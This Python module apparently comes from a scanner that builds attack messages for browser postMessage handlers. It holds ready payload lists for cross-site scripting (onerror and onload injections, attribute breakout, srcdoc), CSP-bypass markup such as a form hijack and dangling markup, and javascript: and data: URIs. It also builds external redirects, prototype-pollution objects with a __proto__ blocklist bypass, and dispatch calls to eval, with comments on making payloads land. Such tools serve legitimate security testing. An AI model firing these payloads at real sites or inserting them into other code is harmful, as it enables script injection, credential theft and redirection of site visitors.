"""
Payload construction.

Payloads are built *from the handler*, not sprayed blindly: the reconstructed
message shape supplies the constants the handler demands (`type`, `action`,
`msg_type`, switch cases) and the property names that reach the sink, so the
first message usually lands instead of the fiftieth.

Every payload carries the token `__PMH_CANARY__`, replaced late:
  * PoC files            -> alert(document.domain)-style visible proof
  * browser confirmation -> a beacon call the harness can observe
"""

from __future__ import annotations

import itertools
import json
from dataclasses import dataclass, field

from . import utils as U

CANARY = "__PMH_CANARY__"
CANARY_URL = "__PMH_CANARY_URL__"
POLLUTION_KEY = "pmhPolluted"

# Property names that most often carry the dangerous value, ordered by how often
# they show up in real handlers.
COMMON_SINK_KEYS = [
    "html", "body", "content", "markup", "message", "msg", "text", "value",
    "template", "data", "payload", "result", "description", "title", "url",
    "src", "href", "link", "redirect", "next", "callback", "cb", "code",
]

# Keys that usually select a branch inside the handler.
COMMON_TYPE_KEYS = ["type", "action", "cmd", "command", "method", "event",
                    "eventName", "msg_type", "name", "kind", "op"]

HTML_PAYLOADS = [
    ('img-onerror', '<img src=x onerror="%s">' % CANARY),
    # unquoted attribute: survives handlers that JSON.stringify() the message into
    # HTML (which turns every " into \" and kills quoted-attribute payloads).
    # The canary is deliberately free of spaces and double quotes.
    ('unquoted-img', '<img src=x onerror=%s>' % CANARY),
    ('svg-onload', '<svg/onload="%s">' % CANARY),
    ('breakout-img', '"><img src=x onerror="%s">' % CANARY),
    ('iframe-srcdoc', '<iframe srcdoc="&lt;script&gt;%s&lt;/script&gt;"></iframe>' % CANARY),
    ('details-ontoggle', '<details open ontoggle="%s">' % CANARY),
]

# Under a nonce/hash CSP an injected `onerror` never runs, but the markup is still
# parsed - these prove injection with a network callback instead of script.
MARKUP_ONLY_PAYLOADS = [
    ('img-load', "<img src='%s&m=img'>" % CANARY_URL),
    ('dangling-markup', "<img src='%s&m=dangling&x=" % CANARY_URL),
    ('form-hijack', "<form action='%s' method='POST' id='pmh'>"
                    "<input name='stolen' value='1'></form>" % CANARY_URL),
    ('base-hijack', "<base href='%s/'>" % CANARY_URL),
]

JS_PAYLOADS = [
    ('raw-js', CANARY),
    ('string-timer', CANARY),
]

NAV_PAYLOADS = [
    ('javascript-uri', 'javascript:%s' % CANARY),
    ('data-uri', 'data:text/html,<script>%s</script>' % CANARY),
    ('external-redirect', CANARY_URL),
]

# the keys a recursive merge is most often handed when the handler does not pass
# the message itself: `merge(CONFIG, d.options)`, `extend(state, d.settings)`
POLLUTION_CONTAINERS = ["options", "config", "settings", "data", "payload", "params",
                        "props", "state", "opts"]

DISPATCH_METHODS = ["addKeyBinding", "constructor", "eval", "toString", "setState",
                    "configure", "init", "render", "open", "navigate"]


@dataclass
class Message:
    label: str
    value: object                 # python object, or str for string protocols
    wire: str = "object"          # object | json | string
    targets: str = ""             # sink category this payload aims at
    note: str = ""
    trigger: object = None        # optional follow-up message (pollution -> render)
    meta: dict = field(default_factory=dict)

    def js_literal(self) -> str:
        """Serialise for embedding into a PoC / harness."""
        if self.wire == "json":
            return json.dumps(json.dumps(self.value, ensure_ascii=False))
        if self.wire == "string":
            return json.dumps(self.value, ensure_ascii=False)
        return json.dumps(self.value, ensure_ascii=False)

    def trigger_literal(self):
        if self.trigger is None:
            return None
        if self.wire == "json":
            return json.dumps(json.dumps(self.trigger, ensure_ascii=False))
        return json.dumps(self.trigger, ensure_ascii=False)


# --------------------------------------------------------------------------

def _payloads_for(category: str):
    if category == "js-exec":
        return JS_PAYLOADS
    if category == "navigation":
        return NAV_PAYLOADS
    if category in ("storage", "network", "relay"):
        return [("marker", "%s" % CANARY_URL)]
    return HTML_PAYLOADS


def _wire_for(shape) -> str:
    if shape.data_kind == "json-string":
        return "json"
    if shape.data_kind in ("string", "delimited"):
        return "string"
    return "object"


def _keys_for(shape, category: str):
    """Property names to stuff the payload into, best guesses first."""
    keys = list(shape.sink_keys)
    keys += [p for p in shape.properties if p not in shape.required]
    if category == "navigation":
        keys += ["url", "href", "src", "redirect", "location", "followUpUrl"]
    keys += COMMON_SINK_KEYS
    out, seen = [], set()
    for k in keys:
        if k and k not in seen and k not in shape.required:
            seen.add(k)
            out.append(k)
    return out


TRIGGER_WORDS = ("refresh", "render", "update", "reload", "apply", "init", "redraw",
                 "rerender", "sync", "show")


def _trigger_for(shape):
    """Second message that makes the application re-read polluted properties."""
    wanted = set(shape.required.values())
    for c in shape.constants:
        if c.lower() in TRIGGER_WORDS and c not in wanted:
            key = next(iter(shape.required), "type")
            return {key: c}
    for key, values in shape.alternatives.items():
        for v in values:
            if v not in wanted:
                return {key: v}
    return dict(shape.required) or "refresh"


def _wrap(shape, key: str, payload: str, extra: dict | None = None) -> dict:
    obj = dict(shape.required)
    if extra:
        obj.update(extra)
    obj[key] = payload
    return obj


def _wrap_path(shape, path: str, payload: str, extra: dict | None = None) -> dict:
    """Place the payload at a dotted path: "payload.html" -> {payload:{html: ...}}.

    A handler that reads `d.payload.html` ignores `{payload: "<img ...>"}` - the
    flat key lands on the container and the leaf the handler actually renders
    stays undefined. The message never fires, the run says "no signal", and a
    live bug is written off as clean. The analyser recovers the path; this puts
    the payload where the handler looks.
    """
    obj = dict(shape.required)
    if extra:
        obj.update(extra)
    segs = [s for s in path.split(".") if s]
    if not segs:
        return obj
    cur = obj
    for seg in segs[:-1]:
        nxt = cur.get(seg)
        if not isinstance(nxt, dict):
            nxt = {}
            cur[seg] = nxt
        cur = nxt
    cur[segs[-1]] = payload
    return obj


# containers a nested message is most often wrapped in, for handlers whose exact
# path could not be recovered statically (a sink behind a helper function)
COMMON_CONTAINER_KEYS = ["payload", "data", "detail", "params", "options", "message",
                         "body", "config", "props", "args"]


def _nested_sweep(shape, containers, payload: str, extra: dict | None = None) -> dict:
    """One message that fills several containers with every common leaf name."""
    obj = dict(shape.required)
    if extra:
        obj.update(extra)
    leaf = {k: payload for k in COMMON_SINK_KEYS[:8]}
    for c in containers:
        if c not in shape.required:
            obj[c] = dict(leaf)
    return obj


def build_messages(lis, max_messages: int = 40):
    """Craft the message matrix for one listener."""
    shape = lis.shape
    wire = _wire_for(shape)
    sink = lis.primary_sink
    category = sink.category if sink else "html-injection"
    msgs: list = []

    # --- delimited string protocols (e.g. e.data.split("|")) -------------
    if shape.data_kind == "delimited":
        sep = shape.delimiter or "|"
        prefixes = shape.switch_values or list(shape.required.values()) or [""]
        for pref in prefixes[:3]:
            for name, pl in _payloads_for(category)[:3]:
                value = f"{pref}{sep}{pl}" if pref else pl
                msgs.append(Message(label=f"delim:{pref or 'bare'}:{name}", value=value,
                                    wire="string", targets=category,
                                    note=f"delimited protocol, separator {sep!r}"))
        return msgs[:max_messages]

    # --- plain string protocols ------------------------------------------
    if wire == "string" and not shape.required and not shape.properties:
        for name, pl in _payloads_for(category):
            msgs.append(Message(label=f"string:{name}", value=pl, wire="string",
                                targets=category, note="handler treats e.data as a string"))
        return msgs[:max_messages]

    # --- prototype pollution ---------------------------------------------
    if category == "proto-pollution":
        gadget_html = '<img src=x onerror="%s">' % CANARY
        variants = [
            ("proto-marker", {"__proto__": {POLLUTION_KEY: 1}},
             "pollution probe - check Object.prototype.%s in the target window" % POLLUTION_KEY),
            ("proto-xss-gadget", {"__proto__": {"innerHTML": gadget_html,
                                                "html": gadget_html,
                                                "template": gadget_html,
                                                "src": "data:,%s" % CANARY,
                                                "srcdoc": gadget_html}},
             "classic client-side prototype pollution -> XSS gadgets"),
            ("constructor-proto", {"constructor": {"prototype": {POLLUTION_KEY: 1}}},
             "__proto__-blocklist bypass via constructor.prototype"),
        ]
        trig = _trigger_for(shape)
        # Rule 28 never reached this branch: the pollution object was always put
        # at the message root, so a handler written `merge(CONFIG, d.options)`
        # got `d.options === undefined`, merged nothing, and the run reported no
        # signal on a page that pollutes perfectly well. The container the merge
        # actually reads is recovered the same way every other sink path is.
        containers = U.dedupe(
            [p for p in getattr(shape, "sink_paths", []) if p.split(".")[0]
             not in shape.required]
            + [k for k in shape.sink_keys if k not in shape.required]
            + [k for k in POLLUTION_CONTAINERS if k not in shape.required])
        for label, payload, note in variants:
            body = dict(shape.required)
            body.update(payload)
            msgs.append(Message(label=label, value=body, wire=wire,
                                targets="proto-pollution", note=note, trigger=trig))
            for path in containers[:4]:
                msgs.append(Message(
                    label=f"{label}:{path}", value=_wrap_path(shape, path, payload),
                    wire=wire, targets="proto-pollution", trigger=trig,
                    note=f"{note} - placed at the container the merge reads ({path})"))
        return msgs[:max_messages]

    # --- dynamic dispatch -------------------------------------------------
    if category == "dynamic-dispatch":
        mkey = next((k for k in ("method", "fn", "func", "call", "action", "cmd")
                     if k in shape.properties), "method")
        akey = next((k for k in ("args", "arguments", "params", "argv")
                     if k in shape.properties), "args")
        for meth in DISPATCH_METHODS:
            body = dict(shape.required)
            body[mkey] = meth
            body[akey] = ["%s" % CANARY, '<img src=x onerror="%s">' % CANARY]
            msgs.append(Message(label=f"dispatch:{meth}", value=body, wire=wire,
                                targets="dynamic-dispatch",
                                note=f"invoke {meth}() with attacker-controlled arguments"))
        return msgs[:max_messages]

    # --- branch coverage: one payload set per branch constant --------------
    branch_sets = []
    type_key = next((k for k in COMMON_TYPE_KEYS if k in shape.properties), None)
    if shape.switch_values and type_key:
        branch_sets = [{type_key: v} for v in shape.switch_values]
    for key, values in shape.alternatives.items():
        for v in values[1:4]:                      # values[0] is already in required
            branch_sets.append({key: v})
    if not branch_sets:
        branch_sets = [{}]
    else:
        branch_sets.insert(0, {})                  # plain shape.required first

    keys = _keys_for(shape, category)
    prio_keys = keys[:6] if (shape.sink_keys or shape.properties) else keys[:10]
    variants = _payloads_for(category)
    if getattr(lis, "csp_blocks_inline", False) and category == "html-injection":
        variants = MARKUP_ONLY_PAYLOADS + variants

    # --- the paths the handler actually reads, first ----------------------
    # These are recovered from the sink expression itself, so they are the most
    # likely shape to land - and a matrix truncated at max_messages must not cut
    # them in favour of blind flat-key guesses.
    # A path whose first segment is a constant the handler demands would
    # overwrite that constant with an object and the handler would bail at its
    # own guard - that is a misread shape, not a payload worth sending.
    nested_paths = [p for p in getattr(shape, "sink_paths", [])
                    if "." in p and p.split(".")[0] not in shape.required]
    # Branch coverage comes before payload variety here: a switch handler only
    # reaches the sink under the right constant, so every branch gets the path
    # before any branch gets a fourth HTML variant. The budget keeps a wrong path
    # from eating the whole matrix - the flat keys below still get their turn.
    nested_budget = min(max(8, int(max_messages * 0.6)), max_messages)
    for extra, path, (name, pl) in itertools.product(branch_sets[:4], nested_paths[:4],
                                                     variants[:3]):
        if len(msgs) >= nested_budget:
            break
        msgs.append(Message(
            label=f"{name}:{path}" + (f":{list(extra.values())[0]}" if extra else ""),
            value=_wrap_path(shape, path, pl, extra), wire=wire, targets=category,
            note=f"payload placed at the path the handler reads ({path})"))

    # --- containers the path could not be recovered for --------------------
    # One message covers several containers at once: the handler reads only the
    # one it knows about, and the rest cost nothing.
    containers = U.dedupe([k for k in list(shape.sink_keys) + list(shape.properties)
                           + COMMON_CONTAINER_KEYS if k not in shape.required])[:6]
    if containers:
        name, pl = variants[0]
        msgs.append(Message(label=f"{name}:nested-sweep",
                            value=_nested_sweep(shape, containers, pl), wire=wire,
                            targets=category,
                            note="nested variant: common containers x common leaf names"))

    # Key first, payload variant second. The other way round spread the variants
    # across every candidate key before any key got a second payload - and a
    # handler with a navigation sink does not survive that. `location.href =
    # d.url` fires on a payload that landed on the *wrong* key too: the value is
    # `undefined`, the victim goes to `/undefined`, the handler is gone and the
    # matrix spends a re-arm. Six wrong keys, six re-arms, budget gone - and the
    # payload that proves the bug (`external-redirect` on the *right* key) was
    # still fifteen messages away, landing on a dead document. Measured on a
    # popup-delivered `location.href = d.url`: no signal before,
    # CONFIRMED-REDIRECT after. The key the analyser ranked first now gets every
    # payload family before a lower-ranked key gets its first.
    for extra in branch_sets[:6]:
        for key in prio_keys:
            for name, pl in variants:
                msgs.append(Message(
                    label=f"{name}:{key}" + (f":{list(extra.values())[0]}" if extra else ""),
                    value=_wrap(shape, key, pl, extra), wire=wire, targets=category,
                    note="shape-derived payload"))
                if len(msgs) >= max_messages:
                    return msgs
    # (the nested variants are built above, before the flat keys - a matrix
    # truncated at max_messages used to drop this one, and it was keyed on
    # shape.properties[0], which is normally the `type` constant the handler
    # branches on: the payload overwrote the required value and the handler
    # returned early every time)
    return msgs[:max_messages]


def build_generic_messages(canary_only: bool = False):
    """Blind matrix for handlers whose shape could not be recovered."""
    out = []
    pl = '<img src=x onerror="%s">' % CANARY
    for tkey in COMMON_TYPE_KEYS[:5]:
        for skey in COMMON_SINK_KEYS[:8]:
            out.append(Message(label=f"generic:{tkey}/{skey}",
                               value={tkey: "render", skey: pl}, wire="object",
                               targets="html-injection", note="blind shape probe"))
    out.append(Message(label="generic:flat-string", value=pl, wire="string",
                       targets="html-injection", note="blind shape probe"))
    out.append(Message(label="generic:json-string",
                       value={"type": "render", "html": pl}, wire="json",
                       targets="html-injection", note="blind shape probe"))
    return out


def render(text: str, canary_js: str, canary_url: str) -> str:
    return text.replace(CANARY, canary_js).replace(CANARY_URL, canary_url)


def json_text(value, canary_js: str = CANARY, canary_url: str = CANARY_URL) -> str:
    """The payload as JSON text, with the canary tokens already substituted.

    Safe because `canary_js` contains no double quote (see poc.canary_js): the
    substitution happens inside JSON string values and cannot break out of them.
    """
    return render(json.dumps(value, ensure_ascii=False, default=str),
                  canary_js, canary_url)


def data_expression(value, wire: str, canary_js: str, canary_url: str) -> str:
    """JS source that reproduces one message value inside a <script> block.

    Not simply the object literal, for two reasons that both end in a PoC that
    silently proves nothing:

      * In JS *source*, `{"__proto__": {...}}` sets the object's prototype
        instead of creating an own property, and postMessage serialises with the
        structured clone algorithm, which copies own properties only. A
        prototype-pollution payload written as a literal therefore arrives at the
        handler as `{}`. Anything carrying a `__proto__` key goes through
        JSON.parse, which does create an own property and does survive the clone.
      * A payload may contain `</script>` (the `data:text/html,<script>` one
        does). Emitted raw it closes the PoC's own script block, so every literal
        is markup-escaped on the way out.
    """
    if wire == "string" and isinstance(value, str):
        return U.js_str(render(value, canary_js, canary_url))
    text = json_text(value, canary_js, canary_url)
    if wire == "json":
        return U.js_str(text)                       # the handler JSON.parse()s it
    if '"__proto__"' in text:
        return "JSON.parse(%s)" % U.js_str(text)
    return U.js_inline_json(text)
